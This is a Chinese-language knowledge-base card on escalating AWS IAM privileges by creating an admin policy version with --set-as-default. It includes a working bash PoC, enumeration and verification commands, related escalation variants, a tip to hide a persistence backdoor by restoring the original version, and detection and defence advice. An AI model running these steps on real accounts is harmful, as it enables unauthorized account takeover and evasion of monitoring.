---
id: cloud-cloud-iam-aws-policy-version-default-privesc
title: AWS IAM 策略版本提权：CreatePolicyVersion --set-as-default 绕过 SetDefaultPolicyVersion 权限设为默认管理员策略
type: scenario
domain: cloud
path: cloud/cloud-iam
technique: aws-iam-policy-version-default-privesc
tags:
- cloud
- aws
- iam
- privilege-escalation
- policy-version
- createpolicyversion
- setdefaultpolicyversion
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1094
  verified_at: '2026-12-12T22:43:12+08:00'
  notes: 已对照原文（7236字，0图，img目录为空）核对：SetDefaultPolicyVersion 切换历史版本、CreatePolicyVersion --set-as-default 不需SetDefaultPolicyVersion权限设为默认管理员策略、两条命令与策略JSON均与原文一致；版本上限5/AWS托管策略不可改等按AWS API语义补充；未在真实AWS环境验证
url: /docs/cloud/cloud-iam/cloud-cloud-iam-aws-policy-version-default-privesc/
draft: false
kb_aliases:
- iam:CreatePolicyVersion 提权
- --set-as-default 绕过
- SetDefaultPolicyVersion 提权
- IAM 策略默认版本提权
- 策略版本权限提升
---

## 一句话结论

当低权限 IAM 身份被授予 `iam:CreatePolicyVersion`（作用于某个附加给自己或高权限主体的客户托管策略）时，可创建一个 `Action:* / Resource:*` 的新策略版本并带上 `--set-as-default`：新版本在创建时直接成为默认生效版本，**不需要 `iam:SetDefaultPolicyVersion` 权限**，从而绕过常见的权限校验，立即获得管理员权限；若只拿到 `iam:SetDefaultPolicyVersion`，则可把策略中已存在的高权限版本切换为默认。

## 原理

- **IAM 策略多版本**：一个客户托管策略可保存多个版本（最多 5 个），但只有一个“默认版本”参与权限评估；`SetDefaultPolicyVersion` 用于切换默认版本，`CreatePolicyVersion` 用于新增版本。
- **`--set-as-default` 的语义**：`CreatePolicyVersion` 的 `SetAsDefault` 参数允许“创建新版本并同时设为默认”。这是创建 API 自带的参数，权限检查只针对 `iam:CreatePolicyVersion`，不会额外要求调用者拥有 `iam:SetDefaultPolicyVersion`——这正是绕过点。
- **提权路径**：若该策略附加在攻击者自己的用户/角色上，新版本里的 `Allow *:*` 立即生效，当前凭据直接变成管理员；若策略附加在高权限用户/角色上，则目标主体获得管理员权限，可配合其它凭据或后续操作利用。
- **纯切换路径**：策略历史版本中若已存在更宽权限的版本（如管理员误建后未删除的 v2），仅有 `iam:SetDefaultPolicyVersion` 也能把它切回默认并生效。
- **为什么成立**：AWS IAM 的授权只看“默认版本”的内容；策略版本是可变对象，而创建/切换版本的权限粒度很细、常被误授予“只读/运维”类角色；调用本身是合法 API，不需要任何漏洞。
- **边界**：AWS 托管策略不可创建新版本；permissions boundary、SCP、会话策略仍会限制最终生效权限；策略大小与版本数上限（5）会限制操作；目标策略 ARN 必须落在授权 Resource 范围内。

## 触发条件

- 当前凭据被授予 `iam:CreatePolicyVersion`，且 Resource 覆盖某个附加到自己（或高权限主体）的客户托管策略 ARN。
- 或当前凭据被授予 `iam:SetDefaultPolicyVersion`，且目标策略存在可用的高权限历史版本。
- 没有 permissions boundary/SCP 阻止最终权限；目标策略为 customer managed policy（AWS 托管策略不可改）。
- 攻击者能读取策略列表/版本（`ListAttachedUserPolicies`、`ListPolicyVersions` 等），以便定位目标。

## 利用步骤

1. 枚举：`aws iam list-attached-user-policies --user-name <self>`、`list-attached-role-policies`、`list-user-policies` 找出附加在自身/高权限主体上的客户托管策略；`aws iam list-policy-versions --policy-arn <arn>` 查看现有版本。
2. 编写管理员策略文档 `admin.json`（`Effect: Allow`、`Action: "*"`、`Resource: "*"`）。
3. 创建并设为默认：`aws iam create-policy-version --policy-arn <arn> --policy-document file://admin.json --set-as-default`。
4. 若已有高权限版本：`aws iam set-default-policy-version --policy-arn <arn> --version-id v2`。
5. 验证：`aws sts get-caller-identity`，再调用此前被拒绝的管理 API（如 `aws iam list-users`）确认生效。

## PoC

```bash
# 1) 找到附加在自己身上的客户托管策略
aws iam list-attached-user-policies --user-name "$(aws sts get-caller-identity --query Arn --output text | cut -d/ -f2)"
aws iam list-policy-versions --policy-arn <target_policy_arn>

# 2) 构造管理员策略
cat > admin.json <<'EOF'
{"Version":"2012-10-17","Statement":[{"Effect":"Allow","Action":"*","Resource":"*"}]}
EOF

# 3) 创建新版本并直接设为默认（无需 iam:SetDefaultPolicyVersion）
aws iam create-policy-version --policy-arn <target_policy_arn> \
  --policy-document file://admin.json --set-as-default

# 4) 变体：已有高权限历史版本时，纯切换默认版本
aws iam set-default-policy-version --policy-arn <target_policy_arn> --version-id v2

# 5) 验证
aws sts get-caller-identity
aws iam list-users
```

## 变体与关联

- 变体：`iam:AddUserToGroup`——把自己加入附加了管理员策略的 IAM 组，同样立即继承组权限；先 `aws iam list-attached-group-policies --group-name <group>` 定位高权限组。
- 变体：`iam:AttachUserPolicy`/`PutUserPolicy` 直接附加管理员策略，见关联卡；`CreateAccessKey`/`CreateLoginProfile` 则通过重新签发凭据接管目标用户。
- 变体：把高权限版本切回默认后立即用其权限创建自己的持久化后门（新用户/密钥），再恢复原默认版本降低被发现概率。
- 关联：[[cloud-cloud-iam-aws-dangerous-permission-privesc]]（CreateAccessKey/CreateLoginProfile/AttachUserPolicy/PassRole 四类原语）、[[cloud-cloud-iam-aws-backdoor-user-key-persistence]]（提权后的密钥持久化）、[[huawei-obs-aksk-iam-console-takeover]]（华为云 AddUserToGroup 同类手法）。
- 边界：AWS 托管策略不可改；SCP/boundary 会兜底限制；策略资源 ARN 与授权范围不匹配时 API 直接拒绝；版本数上限 5，需要先删除旧版本。

## 检测与防御

- 检测：CloudTrail 中出现 `CreatePolicyVersion`（尤其带 `setAsDefault=true`）、`SetDefaultPolicyVersion`、`AddUserToGroup` 等高风险 IAM 写操作；策略版本内容出现 `Action:* Resource:*`；同一身份在修改策略后立即访问高权限 API；异常时间/来源 IP。
- 防御：按最小权限授予 IAM 动作，避免把 `CreatePolicyVersion`/`SetDefaultPolicyVersion`/`AddUserToGroup` 给非管理角色；对敏感 IAM 写操作加审批与实时告警；使用 permissions boundary 与 SCP 限制权限上限；定期审计策略版本并删除过宽历史版本；开启 CloudTrail 并集中留存。
